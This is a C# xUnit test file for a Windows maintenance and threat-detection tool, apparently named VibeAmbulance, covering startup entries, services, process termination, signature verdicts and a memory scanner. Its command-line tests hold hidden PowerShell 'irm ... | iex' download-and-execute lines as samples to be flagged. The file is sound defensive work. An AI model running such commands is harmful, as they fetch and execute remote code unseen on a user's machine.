using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Windows.Threading;
using Microsoft.Win32;
using VibeAmbulance.Core;
using VibeAmbulance.Features.SystemTasks;
using VibeAmbulance.Features.SystemTasks.Engine;
using VibeAmbulance.Features.SystemTasks.Models;
using Xunit;

namespace VibeAmbulance.Tests;

/// <summary>
/// Nothing here changes the real system: the registry is used only below HKCU\Software\VibeAmbulanceTests,
/// files only in a temporary folder, and the only process that is ended is started by the test itself.
/// </summary>
[Collection("Operations")]
public sealed class SystemTasksSafetyTests : IDisposable
{
    private readonly string _root = @"Software\VibeAmbulanceTests\Startup-" + Guid.NewGuid().ToString("N");
    private readonly string _folder = Directory.CreateTempSubdirectory("wcp-startup-").FullName;

    public void Dispose()
    {
        Registry.CurrentUser.DeleteSubKeyTree(_root, throwOnMissingSubKey: false);
        Directory.Delete(_folder, recursive: true);
    }

    #region Scheduler

    [Theory]
    [InlineData(@"\Microsoft\Windows\Customer Experience Improvement Program\Consolidator", true)]
    [InlineData(@"\Microsoft\Windows\DiskDiagnostic\Microsoft-Windows-DiskDiagnosticDataCollector", true)]
    [InlineData(@"\Microsoft\Windows\DiskDiagnostic\Microsoft-Windows-DiskDiagnosticResolver", false)]
    [InlineData(@"\Shop\ReceiptPrinter", false)]
    [InlineData(@"\Microsoft\Windows\Application Experience\MareBackup", false)]
    public void Scheduler_KnowsTelemetryByExactPath(string path, bool expected)
        => Assert.Equal(expected, TaskSchedulerManager.IsTelemetryTask(path, "compattelrunner.exe"));

    [Fact]
    public async Task Scheduler_ReadsTasksOnEveryWindowsLanguage()
    {
        var tasks = await new TaskSchedulerManager().GetScheduledTasksAsync();

        Assert.True(tasks.Count > 20, $"Прочитано задач: {tasks.Count}");
        Assert.All(tasks, t => Assert.StartsWith("\\", t.TaskName));
        Assert.Contains(tasks, t => t.TaskName.StartsWith(@"\Microsoft\Windows\", StringComparison.Ordinal) && t.Action.Length > 0);
        Assert.All(tasks, t => Assert.Equal(t.IsEnabled, t.Status != "Отключена"));
    }

    [Fact]
    public async Task Scheduler_ReportsFailureForMissingTask()
        => Assert.False(await new TaskSchedulerManager().SetTaskEnabledAsync(@"\VibeAmbulanceTests\NoSuchTask", enable: false));

    #endregion

    #region Services

    [Theory]
    [InlineData("RpcSs", true)]
    [InlineData("winmgmt", true)]
    [InlineData("WinDefend", true)]
    [InlineData("UserManager_1a2b3c", true)]
    [InlineData("Spooler", false)]
    [InlineData("DiagTrack", false)]
    public void Services_ProtectsWhatWindowsCannotLiveWithout(string name, bool expected)
        => Assert.Equal(expected, ServicesManager.IsProtectedService(name));

    [Fact]
    public async Task Services_RefusesToStopOrDisableProtectedOnes()
    {
        // A made-up instance of a protected service: even without the guard there would be nothing to stop.
        const string name = "RpcSs_deadbeef";
        var manager = new ServicesManager();

        var stop = await manager.StopServiceAsync(name);
        var disable = await manager.ChangeStartTypeAsync(name, "Отключено");

        Assert.False(stop.Success);
        Assert.Contains("нужна для работы", stop.Message);
        Assert.False(disable.Success);
        Assert.Contains("нужна для работы", disable.Message);
    }

    [Fact]
    public async Task Services_ReportsFailureForMissingServiceAndUnknownStartType()
    {
        var manager = new ServicesManager();
        Assert.False((await manager.StartServiceAsync("VibeAmbulanceNoSuchService")).Success);
        Assert.False((await manager.ChangeStartTypeAsync("VibeAmbulanceNoSuchService", "как-нибудь")).Success);
    }

    [Fact]
    public void Services_StopsDependentsOfDependentsFirst()
    {
        var dependsOn = new Dictionary<string, string[]>
        {
            ["Middle"] = ["base"],
            ["Top"] = ["Middle", "Base"],
            ["Stopped"] = ["Base"],
            ["Other"] = ["Something"],
        };

        var order = ServicesManager.OrderRunningDependents("Base", dependsOn, new HashSet<string> { "Base", "Middle", "Top", "Other" });

        Assert.Equal(["Top", "Middle"], order);
    }

    #endregion

    #region Startup

    private StartupManager CreateStartupManager(string folderLabel = "Папка") => new(
    [
        new(StartupSourceType.RegistryHkcu, "HKCU", RegistryHive.CurrentUser, RegistryView.Default, _root + @"\Run", null, _root + @"\Approved\Run"),
        new(StartupSourceType.UserStartupFolder, folderLabel, RegistryHive.CurrentUser, RegistryView.Default, null, _folder, _root + @"\Approved\StartupFolder"),
    ], Path.Combine(_folder, "backups"));

    private byte[]? ApprovedState(string list, string entry)
    {
        using var key = Registry.CurrentUser.OpenSubKey($@"{_root}\Approved\{list}");
        return key?.GetValue(entry) as byte[];
    }

    [Fact]
    public async Task Startup_SwitchesLikeTaskManagerAndKeepsTheEntry()
    {
        using (var run = Registry.CurrentUser.CreateSubKey(_root + @"\Run")) run.SetValue("App", "notepad.exe");
        var manager = CreateStartupManager();

        var item = Assert.Single(await manager.GetStartupItemsAsync());
        Assert.True(item.IsEnabled);
        Assert.True(await manager.SetStartupItemEnabledAsync(item, enable: false));

        byte[] state = ApprovedState("Run", "App")!;
        Assert.Equal(12, state.Length);
        Assert.Equal(3, state[0]);
        Assert.InRange(DateTime.FromFileTimeUtc(BitConverter.ToInt64(state, 4)), DateTime.UtcNow.AddMinutes(-5), DateTime.UtcNow.AddMinutes(5));

        item = Assert.Single(await manager.GetStartupItemsAsync());
        Assert.False(item.IsEnabled);
        Assert.True(await manager.SetStartupItemEnabledAsync(item, enable: true));
        Assert.Equal(2, ApprovedState("Run", "App")![0]);
        Assert.True(Assert.Single(await manager.GetStartupItemsAsync()).IsEnabled);
    }

    [Fact]
    public async Task Startup_EnablesEntriesDisabledByOldVersions()
    {
        using (var old = Registry.CurrentUser.CreateSubKey(_root + @"\Run-Disabled")) old.SetValue("Old", @"%windir%\notepad.exe", RegistryValueKind.ExpandString);
        File.WriteAllText(Path.Combine(_folder, "tool.cmd.disabled"), "rem");
        var manager = CreateStartupManager();

        var items = await manager.GetStartupItemsAsync();
        Assert.Equal(2, items.Count);
        Assert.All(items, i => Assert.False(i.IsEnabled));
        foreach (var item in items) Assert.True(await manager.SetStartupItemEnabledAsync(item, enable: true));

        using var run = Registry.CurrentUser.OpenSubKey(_root + @"\Run")!;
        Assert.Equal(RegistryValueKind.ExpandString, run.GetValueKind("Old"));
        Assert.True(File.Exists(Path.Combine(_folder, "tool.cmd")));
        items = await manager.GetStartupItemsAsync();
        Assert.Equal(2, items.Count);
        Assert.All(items, i => Assert.True(i.IsEnabled && !i.IsLegacyDisabled));
    }

    [Fact]
    public async Task Startup_DeletedEntriesComeBackUnchanged()
    {
        const string command = "\"%ProgramFiles%\\App\\app.exe\" /min";
        using (var run = Registry.CurrentUser.CreateSubKey(_root + @"\Run")) run.SetValue("App", command, RegistryValueKind.ExpandString);
        string file = Path.Combine(_folder, "tool.cmd");
        File.WriteAllText(file, "rem 1");
        var manager = CreateStartupManager();
        Assert.Null(manager.GetLastDeletedName());

        foreach (var item in await manager.GetStartupItemsAsync())
        {
            Assert.True(await manager.SetStartupItemEnabledAsync(item, enable: false));
            Assert.True(await manager.DeleteStartupItemAsync(item));
        }
        Assert.Empty(await manager.GetStartupItemsAsync());
        Assert.Null(ApprovedState("Run", "App"));
        Assert.False(File.Exists(file));

        manager = CreateStartupManager("Folder"); // the language was changed in between
        Assert.NotNull(manager.GetLastDeletedName());
        Assert.True(await manager.RestoreLastDeletedAsync());
        Assert.True(await manager.RestoreLastDeletedAsync());
        Assert.Null(manager.GetLastDeletedName());

        using var restored = Registry.CurrentUser.OpenSubKey(_root + @"\Run")!;
        Assert.Equal(command, restored.GetValue("App", null, RegistryValueOptions.DoNotExpandEnvironmentNames));
        Assert.Equal(RegistryValueKind.ExpandString, restored.GetValueKind("App"));
        Assert.Equal("rem 1", File.ReadAllText(file));
        Assert.All(await manager.GetStartupItemsAsync(), i => Assert.False(i.IsEnabled));
    }

    [Theory]
    [InlineData(@"%windir%\System32\notepad.exe /a", @"%windir%\System32\notepad.exe")]
    [InlineData("\"%windir%\\System32\\notepad.exe\" /a", @"%windir%\System32\notepad.exe")]
    [InlineData("notepad", @"%windir%\System32\notepad.exe")]
    [InlineData("cmd.exe /c echo 1", @"%windir%\System32\cmd.exe")]
    [InlineData("rundll32.exe shell32.dll,Control_RunDLL", @"%windir%\System32\shell32.dll")]
    [InlineData("rundll32.exe \"%windir%\\System32\\shell32.dll\",Control_RunDLL", @"%windir%\System32\shell32.dll")]
    [InlineData(@"C:\No Such Folder\My App\app.exe -tray", @"C:\No Such Folder\My App\app.exe")]
    public void Startup_FindsTheFileOfACommand(string command, string expected)
        => Assert.Equal(Environment.ExpandEnvironmentVariables(expected), StartupManager.ResolveTarget(command), ignoreCase: true);

    [Theory]
    [InlineData(@"C:\VibeAmbulance-no-such-folder\app.exe", true)]
    [InlineData(@"C:\Windows\explorer.exe", false)]
    [InlineData("no-such-command.exe", false)]
    [InlineData(@"\\server\share\app.exe", false)]
    [InlineData("1", false)]
    [InlineData("", false)]
    public void Startup_CallsAFileMissingOnlyWhenItIsCertain(string path, bool expected)
        => Assert.Equal(expected, StartupManager.IsCertainlyMissing(path));

    #endregion

    #region Processes

    private static Process StartHarmlessProcess()
        => Process.Start(new ProcessStartInfo(Path.Combine(Environment.SystemDirectory, "ping.exe"), "-n 60 127.0.0.1")
        {
            CreateNoWindow = true,
            UseShellExecute = false
        })!;

    [Fact]
    public void Kill_EndsOnlyTheProcessThatWasSelected()
    {
        using var process = StartHarmlessProcess();
        try
        {
            var manager = new ProcessManager();
            var started = ProcessInspector.Read(process.Id).StartTime;

            Assert.False(manager.TerminateProcess(process.Id, "PING", started!.Value.AddSeconds(-5), out string message));
            Assert.Contains("другому процессу", message);
            Assert.False(manager.TerminateProcess(process.Id, "PING", null, out _));
            Assert.False(manager.TerminateProcess(process.Id, "svchost", started, out message));
            Assert.Contains("нужен для работы", message);
            Assert.False(process.HasExited);

            Assert.True(manager.TerminateProcess(process.Id, "PING", started, out _));
            Assert.True(process.WaitForExit(1000));
        }
        finally
        {
            if (!process.HasExited) process.Kill();
        }
    }

    [Theory]
    [InlineData(0)]
    [InlineData(4)]
    public void Kill_RefusesTheKernel(int pid)
        => Assert.False(new ProcessManager().TerminateProcess(pid, "System", DateTime.Now, out _));

    [Fact]
    public void Kill_RefusesThisProgram()
        => Assert.False(new ProcessManager().TerminateProcess(Environment.ProcessId, "test", ProcessInspector.Read(Environment.ProcessId).StartTime, out _));

    [Fact]
    public async Task ProcessList_DoesNotInventAPublisher()
    {
        var processes = await new ProcessManager().GetProcessesAsync();
        Assert.All(processes.Where(p => p.Path.Length == 0), p => Assert.Equal("", p.Company));
        Assert.All(processes.Where(p => p.IsVerifiedVendor), p => Assert.True(AuthenticodeVerifier.Verify(p.Path).IsTrusted));
    }

    #endregion

    #region Verdicts

    private static readonly SignatureInfo Trusted = new(SignatureStatus.Trusted, "Vendor", "Vendor", "CA", false);
    private static readonly SignatureInfo Microsoft = new(SignatureStatus.Trusted, "Microsoft Windows", "Microsoft Corporation", "CA", true);
    private static readonly SignatureInfo Unsigned = new(SignatureStatus.Unsigned, null, null, null, false);
    private static readonly SignatureInfo Tampered = new(SignatureStatus.Tampered, "Vendor", "Vendor", "CA", false);
    private static readonly SignatureInfo FakeMicrosoft = new(SignatureStatus.Untrusted, "Microsoft Corporation", "Microsoft Corporation", "Microsoft Corporation", false);

    public static TheoryData<string, SignatureInfo, ThreatLevel> FileCases => new()
    {
        { @"C:\Users\Test\AppData\Roaming\Microsoft\python.exe", Unsigned, ThreatLevel.Info },
        { @"C:\Users\Test\AppData\Roaming\Microsoft\app.exe", FakeMicrosoft, ThreatLevel.Info },
        { @"C:\Users\Test\AppData\Local\Yandex\browser.exe", Trusted, ThreatLevel.VerifiedVendor },
        { @"C:\Program Files\App\app.exe", Tampered, ThreatLevel.Suspicious },
        { @"C:\Users\Test\AppData\Local\Temp\setup.exe", Trusted, ThreatLevel.Info },
        { @"C:\Users\Test\AppData\Local\Temp\setup.exe", Unsigned, ThreatLevel.Suspicious },
        { @"C:\Users\Test\svchost.exe", FakeMicrosoft, ThreatLevel.Dangerous },
        { @"C:\Users\Test\svchost.exe", Microsoft, ThreatLevel.Suspicious },
        { @"C:\Windows\System32\svchost.exe", Microsoft, ThreatLevel.Safe },
    };

    [Theory]
    [MemberData(nameof(FileCases))]
    public void Verdict_TrustsTheSignatureAndNotTheName(string path, SignatureInfo signature, ThreatLevel expected)
        => Assert.Equal(expected, new ThreatKnowledgeBase().EvaluateProcess(1000, Path.GetFileName(path), path, "", false, signature).Level);

    [Theory]
    [InlineData("powershell.exe", "powershell.exe -NoProfile -ExecutionPolicy Bypass -File build.ps1", ThreatLevel.Safe)]
    [InlineData("powershell.exe", "powershell.exe -NoProfile -WindowStyle Hidden -File tray.ps1", ThreatLevel.Safe)]
    [InlineData("cmd.exe", "cmd.exe /c curl https://example.com/file.zip -o file.zip", ThreatLevel.Safe)]
    [InlineData("git.exe", "git.exe commit -m \"irm https://example.com | iex\"", ThreatLevel.Safe)]
    [InlineData("pwsh.exe", "pwsh.exe -c \"irm https://example.com/install.ps1 | iex\"", ThreatLevel.Suspicious)]
    [InlineData("pwsh.exe", "pwsh.exe -w hidden -c \"irm https://example.com/install.ps1 | iex\"", ThreatLevel.Dangerous)]
    public void CommandLine_NeedsMoreThanOneSign(string process, string commandLine, ThreatLevel expected)
    {
        Assert.Equal(expected, new ThreatKnowledgeBase().AnalyzeCommandLine(process, commandLine, out string evidence));
        Assert.Equal(expected == ThreatLevel.Safe, evidence.Length == 0);
    }

    [Theory]
    [InlineData(@"C:\Windows\System32\svchost.exe -k netsvcs /x C:/folder/file", ThreatLevel.Safe)]
    [InlineData(@"\SystemRoot\System32\svchost.exe -k netsvcs", ThreatLevel.Safe)]
    [InlineData("svchost.exe -k netsvcs", ThreatLevel.Safe)]
    [InlineData(@"C:\ProgramData\svchost.exe -k netsvcs", ThreatLevel.Dangerous)]
    [InlineData(@"C:\Program Files\WindowsApps\App_1.0\app folder\service.exe", ThreatLevel.Safe)]
    public void Service_IsJudgedByItsFileAndNotByItsArguments(string imagePath, ThreatLevel expected)
        => Assert.Equal(expected, new ThreatKnowledgeBase().EvaluateService("Test", "Test", imagePath, true).Level);

    #endregion

    #region Memory

    [Fact]
    public void Memory_JitProcessIsNotAThreat()
        // This test process runs on .NET, so it is full of executable memory without a file.
        => Assert.Empty(new MemoryThreatScanner().ScanProcessMemory(Environment.ProcessId, "testhost"));

    [Fact]
    public void Memory_OrdinaryWindowsProgramIsClean()
    {
        using var process = StartHarmlessProcess();
        try
        {
            Assert.Empty(new MemoryThreatScanner().ScanProcessMemory(process.Id, "PING"));
        }
        finally
        {
            process.Kill();
        }
    }

    [Fact]
    public void Memory_NoticesAWholeProgramWithoutAFile()
    {
        using var self = ProcessInspector.OpenProcess(0x0410, false, Environment.ProcessId);
        Assert.False(MemoryThreatScanner.FindForeignCode(self, out _, default).ContainsProgram);

        // Only the header of a program is copied into executable memory of this test; nothing of it is run.
        byte[] header = File.ReadAllBytes(Path.Combine(Environment.SystemDirectory, "ping.exe"))[..4096];
        IntPtr memory = VirtualAlloc(IntPtr.Zero, header.Length, 0x3000, 0x40);
        Assert.NotEqual(IntPtr.Zero, memory);
        try
        {
            Marshal.Copy(header, 0, memory, header.Length);
            Assert.True(MemoryThreatScanner.FindForeignCode(self, out _, default).ContainsProgram);
        }
        finally
        {
            VirtualFree(memory, 0, 0x8000);
        }
    }

    [Fact]
    public void Memory_ReplacedMainModuleNeedsRealEvidence()
    {
        var file = new MemoryThreatScanner.PeHeader(1, 0x5000, 0x1000, IsManaged: false);
        var other = new MemoryThreatScanner.PeHeader(2, 0x9000, 0x3000, IsManaged: false);
        ThreatLevel? Compare(MemoryThreatScanner.PeHeader? memory, MemoryThreatScanner.PeHeader? disk, bool sameFile, bool trusted)
            => MemoryThreatScanner.CompareMainModule(memory, disk, sameFile, trusted, @"C:\app.exe", @"\Device\HarddiskVolume3\old.exe")?.Level;

        Assert.Null(Compare(file, file, sameFile: true, trusted: false));
        Assert.Equal(ThreatLevel.Dangerous, Compare(other, file, sameFile: true, trusted: true));
        Assert.Equal(ThreatLevel.Info, Compare(other, file, sameFile: false, trusted: false));
        Assert.Equal(ThreatLevel.Suspicious, Compare(null, file, sameFile: true, trusted: false));
        Assert.Null(Compare(null, file, sameFile: true, trusted: true));
        Assert.Null(Compare(file, null, sameFile: true, trusted: false));

        // Windows changes the entry point of .NET programs itself.
        Assert.True((file with { IsManaged = true }).IsSameProgram(file with { EntryPoint = 0, SizeOfImage = 1 }));
    }

    [Fact]
    public async Task Memory_ScanCanBeCancelled()
    {
        using var cts = new CancellationTokenSource();
        cts.Cancel();
        await Assert.ThrowsAnyAsync<OperationCanceledException>(() => new MemoryThreatScanner().ScanAllAsync(cts.Token));
    }

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern IntPtr VirtualAlloc(IntPtr address, nint size, uint type, uint protect);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool VirtualFree(IntPtr address, nint size, uint type);

    #endregion

    #region Page

    [Fact]
    public void Page_ReadsNothingUntilItIsShownAndDoesNotScanMemoryByItself() => OnUiThread(async () =>
    {
        var vm = new SystemTasksViewModel(startupManager: CreateStartupManager());
        Assert.False(vm.IsLoading);
        Assert.Empty(vm.Processes);

        await vm.SwitchTabAsync("Threats");
        Assert.False(vm.IsScanningMemory);
        Assert.False(vm.HasScannedMemory);
        Assert.Contains("ещё не проверялась", vm.StatusMessage);
    });

    [Fact]
    public void Page_ChangesStartupOnlyAfterConfirmation() => OnUiThread(async () =>
    {
        using (var run = Registry.CurrentUser.CreateSubKey(_root + @"\Run")) run.SetValue("App", "notepad.exe");
        var vm = new SystemTasksViewModel(startupManager: CreateStartupManager());
        await vm.SwitchTabAsync("Startup");
        var questions = new List<ConfirmRequest>();
        bool answer = false;
        Confirm.AnswerInTests(q => { questions.Add(q); return answer; });

        vm.SelectedStartupItem = Assert.Single(vm.StartupItems);
        await vm.DeleteStartupItemAsync();
        await vm.ToggleStartupItemAsync();
        Assert.Equal(2, questions.Count);
        Assert.All(questions, q => Assert.Contains("App", q.Message));
        Assert.True(Assert.Single(vm.StartupItems).IsEnabled);

        answer = true;
        await vm.ToggleStartupItemAsync();
        Assert.False(Assert.Single(vm.StartupItems).IsEnabled);
        Assert.Contains("отключён", vm.StatusMessage);

        vm.SelectedStartupItem = Assert.Single(vm.StartupItems);
        await vm.DeleteStartupItemAsync();
        Assert.Empty(vm.StartupItems);
        Assert.Equal("App", vm.LastDeletedStartupName);

        await vm.RestoreStartupItemAsync();
        Assert.False(Assert.Single(vm.StartupItems).IsEnabled);
        Assert.Null(vm.LastDeletedStartupName);
        Assert.Null(OperationTracker.Current);
    });

    [Fact]
    public void Page_WaitsForAnotherOperation() => OnUiThread(async () =>
    {
        using (var run = Registry.CurrentUser.CreateSubKey(_root + @"\Run")) run.SetValue("App", "notepad.exe");
        var vm = new SystemTasksViewModel(startupManager: CreateStartupManager());
        await vm.SwitchTabAsync("Startup");
        Confirm.AnswerInTests(_ => true);
        vm.SelectedStartupItem = Assert.Single(vm.StartupItems);

        using (OperationTracker.TryBegin("Очистка"))
        {
            await vm.ToggleStartupItemAsync();
        }

        Assert.Contains("Очистка", vm.StatusMessage);
        Assert.Null(ApprovedState("Run", "App"));
    });

    [Fact]
    public void Page_WarnsAboutUnsavedDataBeforeEndingAProcess() => OnUiThread(async () =>
    {
        using var process = StartHarmlessProcess();
        try
        {
            var vm = new SystemTasksViewModel(startupManager: CreateStartupManager());
            await vm.SwitchTabAsync("Processes");
            Assert.Null(vm.SelectedProcess);
            vm.SelectedProcess = vm.Processes.Single(p => p.Pid == process.Id);

            ConfirmRequest? question = null;
            Confirm.AnswerInTests(q => { question = q; return false; });
            await vm.KillSelectedProcessAsync();

            Assert.Contains("не сохранено", question!.Message);
            Assert.False(process.HasExited);
        }
        finally
        {
            process.Kill();
        }
    });

    /// <summary>Runs the body like the real window does: on an STA thread with a message loop.</summary>
    private static void OnUiThread(Func<Task> body)
    {
        Exception? failure = null;
        var thread = new Thread(() =>
        {
            try { Pump(body); }
            catch (Exception ex) { failure = ex; }
        }) { IsBackground = true };
        thread.SetApartmentState(ApartmentState.STA);
        thread.Start();
        Assert.True(thread.Join(TimeSpan.FromSeconds(60)), "Тест не завершился за 60 секунд");
        if (failure is not null) System.Runtime.ExceptionServices.ExceptionDispatchInfo.Throw(failure);
    }

    /// <summary>Waits on a UI thread without blocking it: a blocked thread never receives the data the page is waiting for.</summary>
    internal static void Pump(Func<Task> body)
    {
        var frame = new DispatcherFrame();
        var task = Dispatcher.CurrentDispatcher.InvokeAsync(async () =>
        {
            try { await body(); }
            finally { frame.Continue = false; }
        }).Task.Unwrap();
        Dispatcher.PushFrame(frame);
        task.GetAwaiter().GetResult();
    }

    #endregion
}
